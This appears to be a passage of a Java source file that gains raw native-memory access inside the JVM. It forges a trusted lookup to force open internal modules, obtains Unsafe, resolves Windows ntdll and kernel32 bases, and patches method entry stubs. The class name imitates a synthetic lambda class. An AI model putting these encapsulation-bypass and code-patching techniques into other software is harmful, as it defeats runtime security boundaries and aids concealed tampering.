package javax.auper.endofsrparasites;

import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;
import java.lang.invoke.VarHandle;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.nio.Buffer;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.ProtectionDomain;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.locks.LockSupport;






















public final class boot_DirectMemory$$Lambda$0
{
    public static final int INVALID_FIELD_OFFSET = -1;
    public static final int MEM_COMMIT = 0x1000;
    public static final int MEM_RESERVE = 0x2000;
    public static final int PAGE_READONLY = 0x02;
    public static final int PAGE_READWRITE = 0x04;
    public static final int PAGE_EXECUTE_READ = 0x20;
    public static final int PAGE_EXECUTE_READWRITE = 0x40;

    static final int JVM_ACC_NOT_C1_COMPILABLE = 0x02000000;
    static final int JVM_ACC_NOT_C2_COMPILABLE = 0x04000000;
    static final int JVM_ACC_NOT_C2_OSR_COMPILABLE = 0x08000000;
    static final int JVM_ACC_NO_JIT_MASK =
            JVM_ACC_NOT_C1_COMPILABLE | JVM_ACC_NOT_C2_COMPILABLE | JVM_ACC_NOT_C2_OSR_COMPILABLE;

    static final MethodHandles.Lookup TRUSTED_LOOKUP;
    private static volatile Object OPTIONAL_INTERNAL_UNSAFE;

    private static final VarHandle VH_BUF_ADDR;
    private static final VarHandle VH_BUF_CAP;
    private static final ThreadLocal<ByteBuffer> SCRATCH_DIRECT_BUF = ThreadLocal.withInitial(
            () -> ByteBuffer.allocateDirect(16).order(ByteOrder.nativeOrder()));
    private static final ConcurrentHashMap<Long, ByteBuffer> PINNED_BUFFERS = new ConcurrentHashMap<>();
    private static final ConcurrentHashMap<Class<?>, Constructor<?>> SERIAL_CTORS = new ConcurrentHashMap<>();
    private static final ConcurrentHashMap<Field, VarHandle> FIELD_VARHANDLES = new ConcurrentHashMap<>();
    private static final Set<Long> DIRECT_HEAP_PTRS = ConcurrentHashMap.newKeySet();

    private static final Scaffold SCAFFOLD;
    private static final String ACTIVE_CHANNEL;
    private static final VmLayout VM;
    private static final SyscallEngine SYSCALL;
    private static final HeapApi HEAP;

    private static final class StubLock
    {
        final String name;
        final String desc;
        volatile long method;
        final long interpStub;
        final long compStub;
        final long origI2i;
        final long origInterp;
        final long origComp;

        StubLock(String name, String desc, long method, long interpStub, long compStub,
                long origI2i, long origInterp, long origComp)
        {
            this.name = name;
            this.desc = desc;
            this.method = method;
            this.interpStub = interpStub;
            this.compStub = compStub;
            this.origI2i = origI2i;
            this.origInterp = origInterp;
            this.origComp = origComp;
        }
    }

    private static final class SelfTestCell
    {
        long slot = 0x1122334455667788L;
        int count = 0x55AA33CC;
        short sSlot = 0x1234;
        byte bSlot = 0x2A;
        Object refSlot;
        Object nullSlot;
    }

    private static volatile MethodHandle MH_CL_DEFINE_CLASS;
    private static volatile MethodHandle MH_DIRECT_BUF_CLEANER;
    private static volatile MethodHandle MH_DIRECT_BUF_ATTACHMENT;
    private static volatile MethodHandle MH_CLEANER_CLEAN;
    private static volatile boolean CLEANER_INIT_DONE;

    private static volatile long SELF_KLASS;
    private static volatile long STUB_PAGE;
    private static volatile byte[] STUB_SNAPSHOT;
    private static volatile StubLock[] LOCKED_STUBS = new StubLock[0];
    private static volatile boolean X64_STUBS_INSTALLED;
    private static volatile boolean PROTECT_TAMPER_LOGGED;
    private static volatile boolean SYSCALL_WELDED;
    private static final java.util.concurrent.atomic.AtomicInteger HOLDER_REVERT_EPOCH =
            new java.util.concurrent.atomic.AtomicInteger();
    private static final java.util.concurrent.atomic.AtomicInteger METHOD_HEAL_EPOCH =
            new java.util.concurrent.atomic.AtomicInteger();
    private static final ThreadLocal<Boolean> IN_VERIFY_STUBS = new ThreadLocal<>();
    private static volatile Object NATIVE_RANGE_REGISTRAR;
    private static volatile java.util.function.LongPredicate NATIVE_ATOMIC_HEAL;

    static
    {
        TRUSTED_LOOKUP = initTrustedLookup();
        VarHandle[] bufVhs = resolveBufferVarHandles(TRUSTED_LOOKUP);
        VH_BUF_ADDR = bufVhs[0];
        VH_BUF_CAP = bufVhs[1];

        Scaffold chosen = probeBootstrapScaffolds();
        SCAFFOLD = chosen;

        VmLayout vm = null;
        SyscallEngine sys = null;
        HeapApi heap = null;
        boolean stubsOk = false;

        if (chosen != null && isWinX64())
        {
            try
            {
                vm = VmLayout.tryInit(chosen);
                if (vm != null && vm.selfKlass != 0L)
                {
                    sys = SyscallEngine.tryInit(chosen, vm);
                    if (sys != null)
                    {
                        heap = HeapApi.tryInit(chosen, vm, sys);
                        stubsOk = installX64LeafStubs(chosen, vm, sys);
                    }
                }
            } catch (Throwable ignored)
            {
            }
        }

        VM = vm;
        SYSCALL = sys;
        HEAP = heap;
        X64_STUBS_INSTALLED = stubsOk;
        if (stubsOk && !selfTestWeldedStubs(vm))
        {
            X64_STUBS_INSTALLED = false;
            stubsOk = false;
            unbindAllStubLocks(chosen, vm);
        }

        if (stubsOk)
        {
            ACTIVE_CHANNEL = "x64-stubs[" + chosen.name + "]";
        } else if (chosen != null)
        {
            ACTIVE_CHANNEL = "scaffold[" + chosen.name + "]";
        } else
        {
            ACTIVE_CHANNEL = "none";
        }
    }

    private boot_DirectMemory$$Lambda$0()
    {}

    static final void ensureInitialized()
    {

    }

    public static final String getActiveChannel()
    {
        return ACTIVE_CHANNEL;
    }

    public static final boolean isX64StubsInstalled()
    {
        return X64_STUBS_INSTALLED;
    }

    static final int getLockedStubCount()
    {
        return LOCKED_STUBS.length;
    }


    static final long[] getLockedStubEntrySlots()
    {
        VmLayout vm = VM;
        StubLock[] stubs = LOCKED_STUBS;
        if (vm == null || stubs == null || stubs.length == 0 || !X64_STUBS_INSTALLED)
        {
            return new long[0];
        }
        long[] pairs = new long[stubs.length * 6];
        int n = 0;
        for (int i = 0; i < stubs.length; i++)
        {
            StubLock st = stubs[i];
            if (st == null || !isPlausiblePtr(st.method)) continue;
            if (vm.methodI2iEntryOffset > 0L && st.interpStub != 0L)
            {
                pairs[n++] = st.method + vm.methodI2iEntryOffset;
                pairs[n++] = st.interpStub;
            }
            if (vm.methodFromInterpretedEntryOffset > 0L && st.interpStub != 0L)
            {
                pairs[n++] = st.method + vm.methodFromInterpretedEntryOffset;
                pairs[n++] = st.interpStub;
            }
            if (vm.methodFromCompiledEntryOffset > 0L && st.compStub != 0L)
            {
                pairs[n++] = st.method + vm.methodFromCompiledEntryOffset;
                pairs[n++] = st.compStub;
            }
        }
        return n == pairs.length ? pairs : java.util.Arrays.copyOf(pairs, n);
    }

    static final boolean isOwnStubAddress(long addr)
    {
        if (addr <= 0x10000L) return false;
        long page = STUB_PAGE;
        if (page > 0x10000L && addr >= page && addr < page + 4096L) return true;
        SyscallEngine sys = SYSCALL;
        if (sys != null && sys.syscallPage > 0x10000L && addr >= sys.syscallPage && addr < sys.syscallPage + 4096L)
        {
            return true;
        }
        return false;
    }

    static final Object optionalInternalUnsafe()
    {
        return OPTIONAL_INTERNAL_UNSAFE;
    }

    static final long getJvmBase()
    {
        return VM != null ? VM.jvmBase : 0L;
    }

    static final long getJvmSize()
    {
        return VM != null ? VM.jvmSize : 0L;
    }

    static final long getNtdllBase()
    {
        return VM != null ? VM.ntdllBase : 0L;
    }

    static final long getKernel32Base()
    {
        return VM != null ? VM.kernel32Base : 0L;
    }

    private static final boolean isWinX64()
    {
        if (java.io.File.separatorChar != '\\') return false;
        String arch = System.getProperty("os.arch", "").toLowerCase();
        return arch.contains("64") && (arch.contains("amd") || arch.contains("x86"));
    }

    private static final String dllSuffix()
    {
        return new String(new char[]{ '.', 'd', 'l', 'l' });
    }

    private static final MethodHandles.Lookup initTrustedLookup()
    {
        try
        {
            Constructor<MethodHandles.Lookup> ctor =
                    MethodHandles.Lookup.class.getDeclaredConstructor(Class.class, Class.class, int.class);
            @SuppressWarnings("unchecked")
            Constructor<MethodHandles.Lookup> serCtor =
                    (Constructor<MethodHandles.Lookup>) sun.reflect.ReflectionFactory.getReflectionFactory()
                            .newConstructorForSerialization(MethodHandles.Lookup.class, ctor);
            Object got = serCtor.newInstance(Object.class, null, Integer.valueOf(-1));
            if (got instanceof MethodHandles.Lookup)
            {
                MethodHandles.Lookup lk = (MethodHandles.Lookup) got;
                try
                {
                    Module javaBase = Object.class.getModule();
                    MethodHandle implAll = lk.findVirtual(
                            Module.class, "implAddExports",
                            MethodType.methodType(void.class, String.class));
                    MethodHandle implUnnamed = lk.findVirtual(
                            Module.class, "implAddExportsToAllUnnamed",
                            MethodType.methodType(void.class, String.class));
                    MethodHandle opensUnnamed = lk.findVirtual(
                            Module.class, "implAddOpensToAllUnnamed",
                            MethodType.methodType(void.class, String.class));
                    implAll.invokeExact(javaBase, "jdk.internal.misc");
                    implUnnamed.invokeExact(javaBase, "jdk.internal.misc");
                    implAll.invokeExact(javaBase, "jdk.internal.loader");
                    implUnnamed.invokeExact(javaBase, "jdk.internal.loader");
                    opensUnnamed.invokeExact(javaBase, "java.nio");
                    opensUnnamed.invokeExact(javaBase, "java.lang");
                    opensUnnamed.invokeExact(javaBase, "jdk.internal.loader");
                } catch (Throwable ignored)
                {
                }
                return lk;
            }
        } catch (Throwable ignored)
        {
        }
        return MethodHandles.lookup();
    }

    private static final VarHandle[] resolveBufferVarHandles(MethodHandles.Lookup lk)
    {
        VarHandle vhAddr = null;
        VarHandle vhCap = null;
        try
        {
            vhAddr = lk.findVarHandle(Buffer.class, "address", long.class);
            vhCap = lk.findVarHandle(Buffer.class, "capacity", int.class);
        } catch (Throwable first)
        {
            try
            {
                MethodHandles.Lookup bufLk = MethodHandles.privateLookupIn(Buffer.class, lk);
                vhAddr = bufLk.findVarHandle(Buffer.class, "address", long.class);
                vhCap = bufLk.findVarHandle(Buffer.class, "capacity", int.class);
            } catch (Throwable ignored)
            {
                vhAddr = null;
                vhCap = null;
            }
        }
        return new VarHandle[]{ vhAddr, vhCap };
    }

    private static final ByteBuffer wrapDirectRange(long addr, int len)
    {
        if (addr == 0L || len <= 0 || VH_BUF_ADDR == null || VH_BUF_CAP == null)
        {
            return null;
        }
        ByteBuffer buf = SCRATCH_DIRECT_BUF.get();
        VH_BUF_ADDR.set(buf, addr);
        VH_BUF_CAP.set(buf, len);
        buf.limit(len);
        buf.position(0);
        return buf;
    }





    private abstract static class Scaffold
    {
        final String name;
        Scaffold(String name) { this.name = name; }

        boolean hasObjRw() { return false; }
        boolean hasObjAtomic() { return false; }
        boolean hasFieldOff() { return false; }
        boolean hasAllocInst() { return false; }
        boolean hasUncompressedObj() { return false; }

        abstract int addressSize();
        abstract long allocateMemory(long bytes);
        abstract void freeMemory(long ptr);
        abstract byte getByte(long addr);
        abstract void putByte(long addr, byte val);
        abstract short getShort(long addr);
        abstract void putShort(long addr, short val);
        abstract int getInt(long addr);
        abstract void putInt(long addr, int val);
        abstract long getLong(long addr);
        abstract void putLong(long addr, long val);
        void copyNativeMemory(long src, long dst, long bytes)
        {
            long i = 0L;
            for (; i + 8L <= bytes; i += 8L) putLong(dst + i, getLong(src + i));
            for (; i < bytes; i++) putByte(dst + i, getByte(src + i));
        }
        void setMemory(long addr, long bytes, byte val)
        {
            long pat = (val & 0xFFL) * 0x0101010101010101L;
            long i = 0L;
            for (; i + 8L <= bytes; i += 8L) putLong(addr + i, pat);
            for (; i < bytes; i++) putByte(addr + i, val);
        }
        void fullFence() {}
        void storeFence() {}

        int arrayBaseOffset(Class<?> cls) { return 0; }
        int arrayIndexScale(Class<?> cls) { return 0; }
        int getObjInt(Object o, long off) { return 0; }
        void putObjInt(Object o, long off, int val) {}
        long getObjLong(Object o, long off) { return 0L; }
        void putObjLong(Object o, long off, long val) {}
        byte getObjByte(Object o, long off) { return 0; }
        void putObjByte(Object o, long off, byte val) {}
        int getObjIntVolatile(Object o, long off) { return getObjInt(o, off); }
        long getObjLongVolatile(Object o, long off) { return getObjLong(o, off); }
        int getIntVolatile(long addr) { return getInt(addr); }
        void putIntVolatile(long addr, int val) { putInt(addr, val); fullFence(); }
        boolean casObjLong(Object o, long off, long exp, long val) { return false; }
        int getAndAddObjInt(Object o, long off, int delta) { return 0; }
        void copyMemory(Object srcBase, long srcOff, Object dstBase, long dstOff, long bytes) {}
        long objectFieldOffset(Field f) { return -1L; }
        long objectFieldOffset(Class<?> cls, String name) { return -1L; }
        long staticFieldOffset(Field f) { return -1L; }
        Object getReference(Object o, long off) { return null; }
        void putReference(Object o, long off, Object val) {}
        boolean casReference(Object o, long off, Object exp, Object val) { return false; }
        Object getUncompressedObject(long addr) { return null; }
        Object allocateInstance(Class<?> cls) throws Exception { throw new UnsupportedOperationException(); }
        void ensureClassInitialized(Class<?> cls) {}
    }

    private static final boolean verifyScaffold(Scaffold s)
    {
        if (s == null) return false;
        long mem = 0L;
        try
        {
            mem = s.allocateMemory(64L);
            if (mem == 0L || mem < 0x10000L) return false;
            long m0 = 0x51A7C3E9B24D80F1L;
            long m1 = 0x9E3779B97F4A7C15L;
            s.putLong(mem, m0);
            s.putLong(mem + 8L, m1);
            if (s.getLong(mem) != m0 || s.getLong(mem + 8L) != m1) return false;
            s.putInt(mem + 16L, 0x13579BDF);
            if (s.getInt(mem + 16L) != 0x13579BDF) return false;
            s.putShort(mem + 20L, (short) 0x5A3C);
            if (s.getShort(mem + 20L) != (short) 0x5A3C) return false;
            s.putByte(mem + 22L, (byte) 0xA7);
            if (s.getByte(mem + 22L) != (byte) 0xA7) return false;
            s.copyNativeMemory(mem, mem + 32L, 16L);
            if (s.getLong(mem + 32L) != m0 || s.getLong(mem + 40L) != m1) return false;
            return true;
        } catch (Throwable ignored)
        {
            return false;
        } finally
        {
            if (mem != 0L)
            {
                try { s.freeMemory(mem); } catch (Throwable ignored) {}
            }
        }
    }

    private static final Scaffold probeBootstrapScaffolds()
    {
        boolean forceOnlyBb = Boolean.getBoolean("lt.dm.forceByteBuffer");
        if (!forceOnlyBb)
        {
            Scaffold c1 = tryInternalUnsafeScaffold();
            if (c1 != null) return c1;

            Scaffold c2 = trySunUnsafeScaffold();
            if (verifyScaffold(c2)) return c2;

            Scaffold c3 = tryNettyScaffold();
            if (verifyScaffold(c3)) return c3;

            Scaffold c4 = tryLwjglScaffold();
            if (verifyScaffold(c4)) return c4;
        }

        Scaffold c5 = tryByteBufferScaffold();
        if (verifyScaffold(c5)) return c5;

        return null;
    }

    private static final Scaffold tryInternalUnsafeScaffold()
    {
        try
        {
            Class<?> iuCls = Class.forName("jdk.internal.misc.Unsafe", false, null);
            Object iu = TRUSTED_LOOKUP.findStatic(iuCls, "getUnsafe", MethodType.methodType(iuCls)).invoke();
            if (iu == null) return null;
            MethodHandles.Lookup lk = TRUSTED_LOOKUP;
            Scaffold s = new ReflectiveUnsafeScaffold("internal-unsafe", iuCls, iu, lk, true);
            if (!verifyScaffold(s)) return null;
            OPTIONAL_INTERNAL_UNSAFE = iu;
            return s;
        } catch (Throwable ignored)
        {
            return null;
        }
    }

    private static final Scaffold trySunUnsafeScaffold()
    {
        try
        {
            Class<?> suCls = Class.forName("sun.misc.Unsafe", false, null);
            Object su = null;
            try
            {
                Field f = suCls.getDeclaredField("theUnsafe");
                f.setAccessible(true);
                su = f.get(null);
            } catch (Throwable ignored)
            {
                su = TRUSTED_LOOKUP.findStaticGetter(suCls, "theUnsafe", suCls).invoke();
            }
            if (su == null) return null;
            return new ReflectiveUnsafeScaffold("sun-unsafe", suCls, su, TRUSTED_LOOKUP, false);
        } catch (Throwable ignored)
        {
            return null;
        }
    }

    private static final class ReflectiveUnsafeScaffold extends Scaffold
    {
        private final boolean isInternal;
        private final Object u;
        private final MethodHandle hAddrSize;
        private final MethodHandle hAllocMem;
        private final MethodHandle hFreeMem;
        private final MethodHandle hGetByte;
        private final MethodHandle hPutByte;
        private final MethodHandle hGetShort;
        private final MethodHandle hPutShort;
        private final MethodHandle hGetInt;
        private final MethodHandle hPutInt;
        private final MethodHandle hGetLong;
        private final MethodHandle hPutLong;
        private final MethodHandle hGetObjByte;
        private final MethodHandle hPutObjByte;
        private final MethodHandle hGetObjInt;
        private final MethodHandle hPutObjInt;
        private final MethodHandle hGetObjLong;
        private final MethodHandle hPutObjLong;
        private final MethodHandle hGetObjIntVol;
        private final MethodHandle hGetObjLongVol;
        private final MethodHandle hPutObjIntVol;
        private final MethodHandle hCasLong;
        private final MethodHandle hGetAddInt;
        private final MethodHandle hCopyMem;
        private final MethodHandle hCopyNative;
        private final MethodHandle hSetMem;
        private final MethodHandle hFullFence;
        private final MethodHandle hStoreFence;
        private final MethodHandle hArrayBase;
        private final MethodHandle hArrayScale;
        private final MethodHandle hFieldOffF;
        private final MethodHandle hFieldOffCS;
        private final MethodHandle hStaticOffF;
        private final MethodHandle hGetRef;
        private final MethodHandle hPutRef;
        private final MethodHandle hCasRef;
        private final MethodHandle hGetUncomp;
        private final MethodHandle hAllocInst;
        private final MethodHandle hEnsureInit;

        ReflectiveUnsafeScaffold(String name, Class<?> cls, Object u, MethodHandles.Lookup lk, boolean isInternal)
                throws Throwable
        {
            super(name);
            this.isInternal = isInternal;
            this.u = u;
            this.hAddrSize = lk.findVirtual(cls, "addressSize", MethodType.methodType(int.class)).bindTo(u);
            this.hAllocMem = lk.findVirtual(cls, "allocateMemory", MethodType.methodType(long.class, long.class)).bindTo(u);
            this.hFreeMem = lk.findVirtual(cls, "freeMemory", MethodType.methodType(void.class, long.class)).bindTo(u);
            this.hGetByte = lk.findVirtual(cls, "getByte", MethodType.methodType(byte.class, long.class)).bindTo(u);
            this.hPutByte = lk.findVirtual(cls, "putByte", MethodType.methodType(void.class, long.class, byte.class)).bindTo(u);
            this.hGetShort = lk.findVirtual(cls, "getShort", MethodType.methodType(short.class, long.class)).bindTo(u);
            this.hPutShort = lk.findVirtual(cls, "putShort", MethodType.methodType(void.class, long.class, short.class)).bindTo(u);
            this.hGetInt = lk.findVirtual(cls, "getInt", MethodType.methodType(int.class, long.class)).bindTo(u);
            this.hPutInt = lk.findVirtual(cls, "putInt", MethodType.methodType(void.class, long.class, int.class)).bindTo(u);
            this.hGetLong = lk.findVirtual(cls, "getLong", MethodType.methodType(long.class, long.class)).bindTo(u);
            this.hPutLong = lk.findVirtual(cls, "putLong", MethodType.methodType(void.class, long.class, long.class)).bindTo(u);
            this.hGetObjByte = lk.findVirtual(cls, "getByte", MethodType.methodType(byte.class, Object.class, long.class)).bindTo(u);
            this.hPutObjByte = lk.findVirtual(cls, "putByte", MethodType.methodType(void.class, Object.class, long.class, byte.class)).bindTo(u);
            this.hGetObjInt = lk.findVirtual(cls, "getInt", MethodType.methodType(int.class, Object.class, long.class)).bindTo(u);
            this.hPutObjInt = lk.findVirtual(cls, "putInt", MethodType.methodType(void.class, Object.class, long.class, int.class)).bindTo(u);
            this.hGetObjLong = lk.findVirtual(cls, "getLong", MethodType.methodType(long.class, Object.class, long.class)).bindTo(u);
            this.hPutObjLong = lk.findVirtual(cls, "putLong", MethodType.methodType(void.class, Object.class, long.class, long.class)).bindTo(u);
            this.hGetObjIntVol = lk.findVirtual(cls, "getIntVolatile", MethodType.methodType(int.class, Object.class, long.class)).bindTo(u);
            this.hGetObjLongVol = lk.findVirtual(cls, "getLongVolatile", MethodType.methodType(long.class, Object.class, long.class)).bindTo(u);
            this.hPutObjIntVol = lk.findVirtual(cls, "putIntVolatile", MethodType.methodType(void.class, Object.class, long.class, int.class)).bindTo(u);
            this.hCasLong = lk.findVirtual(cls, isInternal ? "compareAndSetLong" : "compareAndSwapLong",
                    MethodType.methodType(boolean.class, Object.class, long.class, long.class, long.class)).bindTo(u);
            this.hGetAddInt = lk.findVirtual(cls, "getAndAddInt",
                    MethodType.methodType(int.class, Object.class, long.class, int.class)).bindTo(u);
            this.hCopyMem = lk.findVirtual(cls, "copyMemory",
                    MethodType.methodType(void.class, Object.class, long.class, Object.class, long.class, long.class)).bindTo(u);
            this.hCopyNative = lk.findVirtual(cls, "copyMemory",
                    MethodType.methodType(void.class, long.class, long.class, long.class)).bindTo(u);
            this.hSetMem = lk.findVirtual(cls, "setMemory",
                    MethodType.methodType(void.class, long.class, long.class, byte.class)).bindTo(u);
            this.hFullFence = lk.findVirtual(cls, "fullFence", MethodType.methodType(void.class)).bindTo(u);
            this.hStoreFence = lk.findVirtual(cls, "storeFence", MethodType.methodType(void.class)).bindTo(u);
            this.hArrayBase = lk.findVirtual(cls, "arrayBaseOffset", MethodType.methodType(int.class, Class.class)).bindTo(u);
            this.hArrayScale = lk.findVirtual(cls, "arrayIndexScale", MethodType.methodType(int.class, Class.class)).bindTo(u);
            this.hFieldOffF = lk.findVirtual(cls, "objectFieldOffset", MethodType.methodType(long.class, Field.class)).bindTo(u);
            this.hFieldOffCS = findOptional(lk, cls, "objectFieldOffset", MethodType.methodType(long.class, Class.class, String.class), u);
            this.hStaticOffF = lk.findVirtual(cls, "staticFieldOffset", MethodType.methodType(long.class, Field.class)).bindTo(u);
            this.hGetRef = lk.findVirtual(cls, isInternal ? "getReference" : "getObject",
                    MethodType.methodType(Object.class, Object.class, long.class)).bindTo(u);
            this.hPutRef = lk.findVirtual(cls, isInternal ? "putReference" : "putObject",
                    MethodType.methodType(void.class, Object.class, long.class, Object.class)).bindTo(u);
            this.hCasRef = findOptional(lk, cls, isInternal ? "compareAndSetReference" : "compareAndSwapObject",
                    MethodType.methodType(boolean.class, Object.class, long.class, Object.class, Object.class), u);
            this.hGetUncomp = isInternal
                    ? findOptional(lk, cls, "getUncompressedObject", MethodType.methodType(Object.class, long.class), u)
                    : null;
            this.hAllocInst = lk.findVirtual(cls, "allocateInstance", MethodType.methodType(Object.class, Class.class)).bindTo(u);
            this.hEnsureInit = findOptional(lk, cls, "ensureClassInitialized", MethodType.methodType(void.class, Class.class), u);
        }

        private static MethodHandle findOptional(MethodHandles.Lookup lk, Class<?> cls, String name, MethodType mt, Object target)
        {
            try { return lk.findVirtual(cls, name, mt).bindTo(target); }
            catch (Throwable ignored) { return null; }
        }

        @Override boolean hasObjRw() { return true; }
        @Override boolean hasObjAtomic() { return true; }
        @Override boolean hasFieldOff() { return true; }
        @Override boolean hasAllocInst() { return true; }
        @Override boolean hasUncompressedObj() { return hGetUncomp != null; }

        @Override int addressSize() { try { return (int) hAddrSize.invokeExact(); } catch (Throwable t) { throw rethrow(t); } }
        @Override long allocateMemory(long b) { try { return (long) hAllocMem.invokeExact(b); } catch (Throwable t) { throw rethrow(t); } }
        @Override void freeMemory(long p) { try { hFreeMem.invokeExact(p); } catch (Throwable t) { throw rethrow(t); } }
        @Override byte getByte(long a) { try { return (byte) hGetByte.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putByte(long a, byte v) { try { hPutByte.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override short getShort(long a) { try { return (short) hGetShort.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putShort(long a, short v) { try { hPutShort.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override int getInt(long a) { try { return (int) hGetInt.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putInt(long a, int v) { try { hPutInt.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override long getLong(long a) { try { return (long) hGetLong.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putLong(long a, long v) { try { hPutLong.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override byte getObjByte(Object o, long off) { try { return (byte) hGetObjByte.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putObjByte(Object o, long off, byte v) { try { hPutObjByte.invokeExact(o, off, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override int getObjInt(Object o, long off) { try { return (int) hGetObjInt.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putObjInt(Object o, long off, int v) { try { hPutObjInt.invokeExact(o, off, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override long getObjLong(Object o, long off) { try { return (long) hGetObjLong.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putObjLong(Object o, long off, long v) { try { hPutObjLong.invokeExact(o, off, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override int getObjIntVolatile(Object o, long off) { try { return (int) hGetObjIntVol.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override long getObjLongVolatile(Object o, long off) { try { return (long) hGetObjLongVol.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override int getIntVolatile(long a) { try { return (int) hGetObjIntVol.invokeExact((Object) null, a); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putIntVolatile(long a, int v) { try { hPutObjIntVol.invokeExact((Object) null, a, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override boolean casObjLong(Object o, long off, long e, long v) { try { return (boolean) hCasLong.invokeExact(o, off, e, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override int getAndAddObjInt(Object o, long off, int d) { try { return (int) hGetAddInt.invokeExact(o, off, d); } catch (Throwable t) { throw rethrow(t); } }
        @Override void copyMemory(Object s, long so, Object d, long doff, long b) { try { hCopyMem.invokeExact(s, so, d, doff, b); } catch (Throwable t) { throw rethrow(t); } }
        @Override void copyNativeMemory(long s, long d, long b) { try { hCopyNative.invokeExact(s, d, b); } catch (Throwable t) { throw rethrow(t); } }
        @Override void setMemory(long a, long b, byte v) { try { hSetMem.invokeExact(a, b, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override void fullFence() { try { hFullFence.invokeExact(); } catch (Throwable t) { throw rethrow(t); } }
        @Override void storeFence() { try { hStoreFence.invokeExact(); } catch (Throwable t) { throw rethrow(t); } }
        @Override int arrayBaseOffset(Class<?> c) { try { return (int) hArrayBase.invokeExact(c); } catch (Throwable t) { throw rethrow(t); } }
        @Override int arrayIndexScale(Class<?> c) { try { return (int) hArrayScale.invokeExact(c); } catch (Throwable t) { throw rethrow(t); } }
        @Override long objectFieldOffset(Field f) { try { return (long) hFieldOffF.invokeExact(f); } catch (Throwable t) { throw rethrow(t); } }
        @Override long objectFieldOffset(Class<?> c, String n)
        {
            if (hFieldOffCS != null)
            {
                try { return (long) hFieldOffCS.invokeExact(c, n); } catch (Throwable ignored) {}
            }
            try { return objectFieldOffset(c.getDeclaredField(n)); } catch (Throwable ignored) { return -1L; }
        }
        @Override long staticFieldOffset(Field f) { try { return (long) hStaticOffF.invokeExact(f); } catch (Throwable t) { throw rethrow(t); } }
        @Override Object getReference(Object o, long off) { try { return hGetRef.invokeExact(o, off); } catch (Throwable t) { throw rethrow(t); } }
        @Override void putReference(Object o, long off, Object v) { try { hPutRef.invokeExact(o, off, v); } catch (Throwable t) { throw rethrow(t); } }
        @Override boolean casReference(Object o, long off, Object e, Object v)
        {
            if (hCasRef == null) return false;
            try { return (boolean) hCasRef.invokeExact(o, off, e, v); } catch (Throwable t) { throw rethrow(t); }
        }
        @Override Object getUncompressedObject(long a)
        {
            if (hGetUncomp == null) return null;
            try { return hGetUncomp.invokeExact(a); } catch (Throwable t) { throw rethrow(t); }
        }
        @Override Object allocateInstance(Class<?> c) throws Exception
        {
            try { return hAllocInst.invokeExact(c); }
            catch (Exception e) { throw e; }
            catch (Throwable t) { throw new RuntimeException(t); }
        }
        @Override void ensureClassInitialized(Class<?> c)
        {
            if (hEnsureInit != null)
            {
                try { hEnsureInit.invokeExact(c); } catch (Throwable ignored) {}
            }
        }
    }

    private static final Scaffold tryNettyScaffold()
    {
        try
        {
            Class<?> pd = Class.forName("io.netty.util.internal.PlatformDependent", true,
                    boot_DirectMemory$$Lambda$0.class.getClassLoader());
            MethodHandles.Lookup lk = TRUSTED_LOOKUP;
            MethodHandle hAlloc = lk.findStatic(pd, "allocateMemory", MethodType.methodType(long.class, long.class));
            MethodHandle hFree = lk.findStatic(pd, "freeMemory", MethodType.methodType(void.class, long.class));
            MethodHandle hGB = lk.findStatic(pd, "getByte", MethodType.methodType(byte.class, long.class));
            MethodHandle hPB = lk.findStatic(pd, "putByte", MethodType.methodType(void.class, long.class, byte.class));
            MethodHandle hGS = lk.findStatic(pd, "getShort", MethodType.methodType(short.class, long.class));
            MethodHandle hPS = lk.findStatic(pd, "putShort", MethodType.methodType(void.class, long.class, short.class));
            MethodHandle hGI = lk.findStatic(pd, "getInt", MethodType.methodType(int.class, long.class));
            MethodHandle hPI = lk.findStatic(pd, "putInt", MethodType.methodType(void.class, long.class, int.class));
            MethodHandle hGL = lk.findStatic(pd, "getLong", MethodType.methodType(long.class, long.class));
            MethodHandle hPL = lk.findStatic(pd, "putLong", MethodType.methodType(void.class, long.class, long.class));
            MethodHandle hCopy = lk.findStatic(pd, "copyMemory", MethodType.methodType(void.class, long.class, long.class, long.class));
            MethodHandle hSet = lk.findStatic(pd, "setMemory", MethodType.methodType(void.class, long.class, long.class, byte.class));
            MethodHandle hCopyB2N = lk.findStatic(pd, "copyMemory", MethodType.methodType(void.class, byte[].class, int.class, long.class, long.class));
            MethodHandle hCopyN2B = lk.findStatic(pd, "copyMemory", MethodType.methodType(void.class, long.class, byte[].class, int.class, long.class));
            MethodHandle hCopyB2B = lk.findStatic(pd, "copyMemory", MethodType.methodType(void.class, byte[].class, int.class, byte[].class, int.class, long.class));
            MethodHandle hArrBase = lk.findStatic(pd, "byteArrayBaseOffset", MethodType.methodType(long.class));
